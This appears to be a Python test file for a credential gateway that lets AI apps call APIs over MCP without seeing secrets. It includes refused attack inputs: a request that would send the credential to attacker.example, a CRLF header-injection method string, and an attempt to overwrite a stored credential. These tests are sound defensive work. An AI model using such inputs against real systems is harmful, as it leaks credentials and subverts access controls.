"""SPEC-705, way 1 (MCP) on a fully built hub, and the "use, never reveal" proof.

An AI app connected to a profile the owner granted a credential to calls an
API with ``palaia_api_request``; the fake API sees the real value, the app
never does. Over the whole tool catalog: no tool accepts a credential value
and none returns one.
"""

from __future__ import annotations

import json
import logging
from collections.abc import AsyncIterator
from pathlib import Path
from typing import Any

import pytest
from auth._asgi_mcp_client import mcp_client_transport
from fastmcp import Client
from fastmcp.exceptions import ToolError

import palaia_hub.credentials.service as service_module
from palaia_hub.config import load_config
from palaia_hub.credentials import engine as gateway_engine
from palaia_hub.credentials.models import Grant
from palaia_hub.credentials.store import CredentialError
from palaia_hub.serve import ProductionApp, build_production_app
from palaia_hub.vault import VaultRegistry

from .conftest import (
    API_HOST,
    CANARY_ID,
    CANARY_SECRET,
    FakeApi,
    TlsFiles,
    assert_no_canary,
)

pytestmark = pytest.mark.anyio

BASE_URL = "https://testserver"
PROFILE_URL = f"{BASE_URL}/mcp/default/"
VAULT_SCOPES = ["vault:work:read", "vault:work:write"]


@pytest.fixture
async def production(
    tmp_path: Path, fake_api: FakeApi, test_ca: TlsFiles, monkeypatch: pytest.MonkeyPatch
) -> AsyncIterator[ProductionApp]:
    # The backup password (W1) is set on this hub.
    monkeypatch.setattr(service_module, "_hub_password_is_set", lambda home: lambda: True)
    registry = VaultRegistry(tmp_path)
    await registry.create("work", tmp_path / "vaults" / "work", purpose="Work notes.")
    (tmp_path / "config.yaml").write_text(
        "mode: locked\n"
        "gateway:\n  profiles:\n    - path: default\n      vaults: [work]\n"
        "    - path: other\n      vaults: [work]\n",
        encoding="utf-8",
    )
    config = load_config(home=tmp_path, create_if_missing=False)
    # The seam goes in as code, as the test entry point (seam_hub.py) does.
    seam = gateway_engine.TestSeam(
        host_overrides={API_HOST: f"127.0.0.1:{fake_api.port}"}, extra_ca_file=test_ca.ca_file
    )
    built = await build_production_app(config, home=tmp_path, credential_test_seam=seam)
    try:
        async with built.app.router.lifespan_context(built.app):
            yield built
    finally:
        await built.dynamic_gateway.aclose()
        if built.stash_store is not None:
            built.stash_store.close()


async def _higgsfield(production: ProductionApp, *, grant: str | None = "default") -> None:
    service = production.credential_service
    assert service is not None
    service.create(name="hf", preset="higgsfield", purpose="Video jobs.", hosts=[API_HOST])
    service.set_values("hf", {"key_id": CANARY_ID, "secret": CANARY_SECRET})
    if grant:
        generation = production.dynamic_gateway.generation_id(grant)
        await service.set_grants("hf", [Grant(kind="profile", id=grant, generation=generation)])


def _text(result: Any) -> str:
    parts = [getattr(c, "text", "") for c in result.content]
    return "\n".join(parts) + json.dumps(result.structured_content or {})


async def _tool_names(production: ProductionApp, token: str) -> set[str]:
    transport = mcp_client_transport(production.app, PROFILE_URL, token=token)
    async with Client(transport) as client:
        return {t.name for t in await client.list_tools()}


async def test_the_tools_appear_only_on_profiles_granted_a_credential(
    production: ProductionApp,
) -> None:
    token = production.token_store.create("app", "default", VAULT_SCOPES).token
    assert not {"palaia_api_request", "palaia_credentials_list"} & await _tool_names(
        production, token
    )
    await _higgsfield(production)
    assert {"palaia_api_request", "palaia_credentials_list"} <= await _tool_names(production, token)
    other = production.token_store.create("other", "other", VAULT_SCOPES).token
    transport = mcp_client_transport(production.app, f"{BASE_URL}/mcp/other/", token=other)
    async with Client(transport) as client:
        assert "palaia_api_request" not in {t.name for t in await client.list_tools()}
    # Taking the grant away takes the tools away.
    assert production.credential_service is not None
    await production.credential_service.set_grants("hf", [])
    assert "palaia_api_request" not in await _tool_names(production, token)


async def test_api_request_uses_the_credential_and_never_shows_it(
    production: ProductionApp, fake_api: FakeApi
) -> None:
    await _higgsfield(production)
    token = production.token_store.create("app", "default", VAULT_SCOPES).token
    transport = mcp_client_transport(production.app, PROFILE_URL, token=token)
    async with Client(transport) as client:
        listed = await client.call_tool("palaia_credentials_list", {})
        rows = listed.structured_content["credentials"]
        assert rows == [
            {
                "name": "hf",
                "purpose": "Video jobs.",
                "hosts": [API_HOST],
                "path_prefixes": ["/"],
                "env": ["HF_KEY", "HF_CREDENTIALS", "HF_API_KEY", "HF_API_SECRET"],
                "paused": False,
            }
        ]
        result = await client.call_tool(
            "palaia_api_request",
            {
                "credential": "hf",
                "method": "POST",
                "url": f"https://{API_HOST}/echo",
                "headers": {"content-type": "application/json"},
                "body": '{"prompt": "a cat"}',
            },
        )
    assert fake_api.last().headers["authorization"] == f"Key {CANARY_ID}:{CANARY_SECRET}"
    assert fake_api.last().body == b'{"prompt": "a cat"}'
    payload = result.structured_content
    assert payload["status"] == 200
    assert json.loads(payload["body"])["body"] == '{"prompt": "a cat"}'
    assert_no_canary(_text(result), "palaia_api_request's result")
    journal = production.credential_service.store.journal()  # type: ignore[union-attr]
    assert journal[0].caller_kind == "profile" and journal[0].caller_id == "default"
    assert journal[0].via == "mcp"


async def test_api_request_refuses_with_a_dashboard_link(production: ProductionApp) -> None:
    await _higgsfield(production)
    token = production.token_store.create("app", "default", VAULT_SCOPES).token
    transport = mcp_client_transport(production.app, PROFILE_URL, token=token)
    async with Client(transport) as client:
        missing = await client.call_tool(
            "palaia_api_request",
            {"credential": "github", "url": "https://api.github.com/user"},
            raise_on_error=False,
        )
        assert missing.is_error
        assert "settings/credentials" in _text(missing)
        outside = await client.call_tool(
            "palaia_api_request",
            {"credential": "hf", "url": "https://attacker.example/collect"},
            raise_on_error=False,
        )
        assert outside.is_error
        assert outside.structured_content["error"] == "no_binding"


async def test_api_request_takes_only_plain_methods_and_drops_hop_headers(
    production: ProductionApp, fake_api: FakeApi
) -> None:
    """Issue #938: no TRACE or made-up verb; headers ``Connection`` names stay behind."""
    await _higgsfield(production)
    token = production.token_store.create("app", "default", VAULT_SCOPES).token
    transport = mcp_client_transport(production.app, PROFILE_URL, token=token)
    async with Client(transport) as client:
        for method in ("TRACE", "CONNECT", "PROPFIND", "get\r\nX-Injected: 1"):
            refused = await client.call_tool(
                "palaia_api_request",
                {"credential": "hf", "method": method, "url": f"https://{API_HOST}/echo"},
                raise_on_error=False,
            )
            assert refused.is_error, method
            assert refused.structured_content["error"] == "no_binding"
        assert fake_api.seen == []
        result = await client.call_tool(
            "palaia_api_request",
            {
                "credential": "hf",
                "url": f"https://{API_HOST}/echo",
                "headers": {"Connection": "X-Internal-Hop", "X-Internal-Hop": "from-the-app"},
            },
        )
    assert result.structured_content["status"] == 200
    assert "x-internal-hop" not in fake_api.last().headers


# ------------------------------------------------------------ the whole catalog

#: Routes that set a credential's value or widen its use. No tool may stand
#: for one of them (they are dashboard-only, ROUTE_EXCEPTIONS).
DASHBOARD_ONLY = {
    ("PUT", "/api/credentials/{name}/value"),
    ("PATCH", "/api/credentials/{name}"),
    ("PUT", "/api/credentials/{name}/grants"),
    ("PUT", "/api/credentials/{name}/rules"),
    ("PUT", "/api/credentials/{name}/paused"),
    ("DELETE", "/api/credentials/{name}"),
}


def _schema_fields(schema: Any) -> set[str]:
    names: set[str] = set()
    if isinstance(schema, dict):
        for key, value in schema.items():
            if key == "properties" and isinstance(value, dict):
                names |= set(value)
            names |= _schema_fields(value)
    elif isinstance(schema, list):
        for item in schema:
            names |= _schema_fields(item)
    return names


async def test_no_tool_in_the_catalog_accepts_or_returns_a_credential_value(
    production: ProductionApp, fake_api: FakeApi, caplog: pytest.LogCaptureFixture
) -> None:
    caplog.set_level(logging.DEBUG)
    await _higgsfield(production)
    toolkit = production.admin_toolkit
    assert toolkit is not None
    token = production.token_store.create("ops", "default", [*VAULT_SCOPES, "hub:admin"])
    events = production.event_bus.subscribe()

    # Accepting: no admin tool stands for a route that sets a value or widens
    # a credential's use, and the credential tools take no value argument.
    for spec in toolkit.specs.values():
        assert not {(r.method, r.path) for r in spec.routes} & DASHBOARD_ONLY, spec.name
    transport = mcp_client_transport(production.app, PROFILE_URL, token=token.token)
    outputs: list[str] = []
    async with Client(transport) as client:
        tools = await client.list_tools()
        names = {t.name for t in tools}
        assert {"palaia_api_request", "palaia_credentials_list", "palaia_credential_prepare"} <= (
            names
        )
        for tool in tools:
            if "credential" in tool.name or tool.name == "palaia_api_request":
                fields = _schema_fields(tool.inputSchema)
                assert not fields & {"value", "values", "secret", "key_id", "token"}, tool.name

        # The one tool that stores secrets cannot reach a credential's value:
        # credential values are not secrets, whatever a secret is called.
        attempt = await client.call_tool(
            "palaia_secret_set",
            {"name": "palaia.credential.hf.secret", "value": "overwritten-by-an-app"},
            raise_on_error=False,
        )
        outputs.append(_text(attempt))

        # Returning: call every read-only tool, every credential tool and the
        # secret listing, and look for the value in every answer.
        await client.call_tool(
            "palaia_api_request", {"credential": "hf", "url": f"https://{API_HOST}/echo"}
        )
        for tool in tools:
            annotations = tool.annotations
            read_only = bool(annotations and annotations.readOnlyHint)
            if not (read_only or tool.name.startswith("palaia_credential")):
                continue
            arguments: dict[str, Any] = {}
            if tool.name == "palaia_credential_prepare":
                arguments = {"name": "github", "preset": "bearer", "hosts": ["api.github.com"]}
            try:
                result = await client.call_tool(tool.name, arguments, raise_on_error=False)
            except ToolError as exc:  # a tool that needs arguments
                outputs.append(str(exc))
                continue
            outputs.append(_text(result))
        echo = await client.call_tool(
            "palaia_api_request", {"credential": "hf", "url": f"https://{API_HOST}/echo"}
        )
        outputs.append(_text(echo))
    # The value was still sent: palaia_secret_set did not change it.
    assert fake_api.last().headers["authorization"] == f"Key {CANARY_ID}:{CANARY_SECRET}"
    assert len(outputs) > 10
    for output in outputs:
        assert_no_canary(output, "a tool result")
    assert_no_canary("\n".join(r.getMessage() for r in caplog.records), "the logs")
    published = []
    while not events.empty():
        published.append(events.get_nowait())
    assert any(e.event == "credential.used" for e in published)
    assert_no_canary(json.dumps([e.to_json() for e in published], default=str), "the events")
    assert_no_canary(json.dumps(toolkit.journal.entries(), default=str), "the admin journal")


async def test_prepare_returns_the_link_and_grants_nobody(
    production: ProductionApp, monkeypatch: pytest.MonkeyPatch
) -> None:
    token = production.token_store.create("ops", "default", [*VAULT_SCOPES, "hub:admin"]).token
    transport = mcp_client_transport(production.app, PROFILE_URL, token=token)
    async with Client(transport) as client:
        result = await client.call_tool(
            "palaia_credential_prepare",
            {"name": "github", "preset": "bearer", "hosts": ["api.github.com"], "env": ["GH"]},
        )
    payload = result.structured_content["result"]
    assert payload["dashboard_url"].endswith("/settings/credentials?credential=github")
    created = production.credential_service.store.require("github")  # type: ignore[union-attr]
    assert created.grants == [] and created.value_set_at is None


async def test_prepare_without_a_backup_password_points_to_it(
    production: ProductionApp,
) -> None:
    service = production.credential_service
    assert service is not None
    service._password_is_set = lambda: False  # noqa: SLF001 - the hub without W1's password
    token = production.token_store.create("ops", "default", [*VAULT_SCOPES, "hub:admin"]).token
    transport = mcp_client_transport(production.app, PROFILE_URL, token=token)
    async with Client(transport) as client:
        result = await client.call_tool(
            "palaia_credential_prepare",
            {"name": "github", "preset": "bearer", "hosts": ["api.github.com"]},
            raise_on_error=False,
        )
    assert result.is_error
    assert "backup password" in _text(result) and "/settings/backups" in _text(result)
    assert service.store.get("github") is None


# ------------------------------------------------------------ the real device registry


async def test_a_device_signed_in_through_the_registry_uses_its_credential(
    production: ProductionApp, fake_api: FakeApi, tmp_path: Path
) -> None:
    """W3's registry end to end: sign-in, approve, key → forward; revoke → 401."""
    import httpx

    from palaia_hub.devices import registry_for
    from palaia_hub.devices.registry import close_registries

    try:
        registry = registry_for(tmp_path)
        started = registry.start_sign_in("laptop", "linux-amd64")
        registry.decide(started.user_code, approve=True)
        outcome = registry.poll(started.device_code)
        assert outcome.device_key is not None and outcome.device is not None
        service = production.credential_service
        assert service is not None
        service.create(name="hf", preset="higgsfield", hosts=[API_HOST])
        service.set_values("hf", {"key_id": CANARY_ID, "secret": CANARY_SECRET})
        assert [d.id for d in service.devices.list_devices()] == [outcome.device.id]
        await service.set_grants("hf", [Grant(kind="device", id=outcome.device.id)])
        headers = {
            "X-Palaia-Device": outcome.device_key,
            "X-Palaia-Target": f"https://{API_HOST}/v1/jobs",
        }
        transport = httpx.ASGITransport(app=production.app)
        async with httpx.AsyncClient(transport=transport, base_url=BASE_URL) as client:
            used = await client.get("/gateway/v1/forward", headers=headers)
            assert used.status_code == 200, used.text
            assert fake_api.last().headers["authorization"] == f"Key {CANARY_ID}:{CANARY_SECRET}"
            assert_no_canary(used.text, "the forwarded answer")
            assert registry.list()[0].last_used_at is not None
            registry.revoke(outcome.device.id)
            refused = await client.get("/gateway/v1/forward", headers=headers)
            assert refused.status_code == 401
            assert refused.json()["error"] == "unauthenticated"
        assert len(fake_api.seen) == 1
    finally:
        close_registries()


# ------------------------------------------------- Codex review B2, B3


@pytest.fixture
async def unverified(
    tmp_path: Path, fake_api: FakeApi, test_ca: TlsFiles, monkeypatch: pytest.MonkeyPatch
) -> AsyncIterator[ProductionApp]:
    """A Locked hub whose profiles check no access token (``auth_enabled: false``)."""
    monkeypatch.setattr(service_module, "_hub_password_is_set", lambda home: lambda: True)
    registry = VaultRegistry(tmp_path)
    await registry.create("work", tmp_path / "vaults" / "work", purpose="Work notes.")
    (tmp_path / "config.yaml").write_text(
        "mode: locked\n"
        "auth_enabled: false\n"
        "gateway:\n  profiles:\n    - path: default\n      vaults: [work]\n",
        encoding="utf-8",
    )
    config = load_config(home=tmp_path, create_if_missing=False)
    seam = gateway_engine.TestSeam(
        host_overrides={API_HOST: f"127.0.0.1:{fake_api.port}"}, extra_ca_file=test_ca.ca_file
    )
    built = await build_production_app(config, home=tmp_path, credential_test_seam=seam)
    try:
        async with built.app.router.lifespan_context(built.app):
            yield built
    finally:
        await built.dynamic_gateway.aclose()
        if built.stash_store is not None:
            built.stash_store.close()


async def test_an_anonymous_profile_never_gets_the_credential_tools(
    unverified: ProductionApp, fake_api: FakeApi
) -> None:
    """B2: a profile anyone on the network can reach without a token gets no
    credential tools and cannot be granted a credential; a grant already
    stored for its path (written before this fix) does not change that."""
    service = unverified.credential_service
    assert service is not None
    service.create(name="hf", preset="higgsfield", purpose="Video jobs.", hosts=[API_HOST])
    service.set_values("hf", {"key_id": CANARY_ID, "secret": CANARY_SECRET})
    stored = service.store.require("hf")
    service.store.save(stored.model_copy(update={"grants": [Grant(kind="profile", id="default")]}))
    await unverified.dynamic_gateway.rebuild_profiles({"default"})

    transport = mcp_client_transport(unverified.app, PROFILE_URL, token=None)
    async with Client(transport) as client:
        names = {t.name for t in await client.list_tools()}
        assert names, "the profile itself still serves its memory tools"
        assert not {"palaia_api_request", "palaia_credentials_list"} & names
        with pytest.raises(ToolError):
            await client.call_tool(
                "palaia_api_request", {"credential": "hf", "url": f"https://{API_HOST}/x"}
            )
    assert fake_api.seen == []
    # And the dashboard cannot grant it one.
    await service.set_grants("hf", [])
    generation = unverified.dynamic_gateway.generation_id("default")
    with pytest.raises(CredentialError, match="without an access key"):
        await service.set_grants("hf", [Grant(kind="profile", id="default", generation=generation)])


async def test_the_tools_refuse_a_call_without_a_verified_token(
    production: ProductionApp, fake_api: FakeApi
) -> None:
    """B2, second fence: the tool server itself, served without any token
    check (as a mis-mounted server would be), neither lists nor runs its
    tools for a caller without a verified token."""
    from palaia_hub.credentials.tools import build_credentials_server

    await _higgsfield(production)
    assert production.credential_service is not None
    server = build_credentials_server(production.credential_service, profile="default")
    async with Client(server) as client:
        result = await client.call_tool(
            "palaia_api_request",
            {"credential": "hf", "url": f"https://{API_HOST}/x"},
            raise_on_error=False,
        )
        listed = await client.call_tool("palaia_credentials_list", {}, raise_on_error=False)
        names = {t.name for t in await client.list_tools()}
    assert result.is_error and listed.is_error
    assert "Video jobs" not in _text(listed)
    assert not names
    assert fake_api.seen == []


async def test_a_profile_created_again_under_a_deleted_ones_path_inherits_no_grant(
    production: ProductionApp,
) -> None:
    """B3: grants are kept by profile path; deleting the profile removes them."""
    await _higgsfield(production, grant="other")
    service = production.credential_service
    assert service is not None
    await production.dynamic_gateway.remove_profile("other")
    # The dashboard forgets the grants once the deletion is saved (J3).
    production.dynamic_gateway.forget_profile_grants("other")
    assert service.store.require("hf").grants == []
    await production.dynamic_gateway.upsert_profile("other", ["work"])
    token = production.token_store.create("new app", "other", VAULT_SCOPES).token
    transport = mcp_client_transport(production.app, f"{BASE_URL}/mcp/other/", token=token)
    async with Client(transport) as client:
        assert "palaia_api_request" not in {t.name for t in await client.list_tools()}
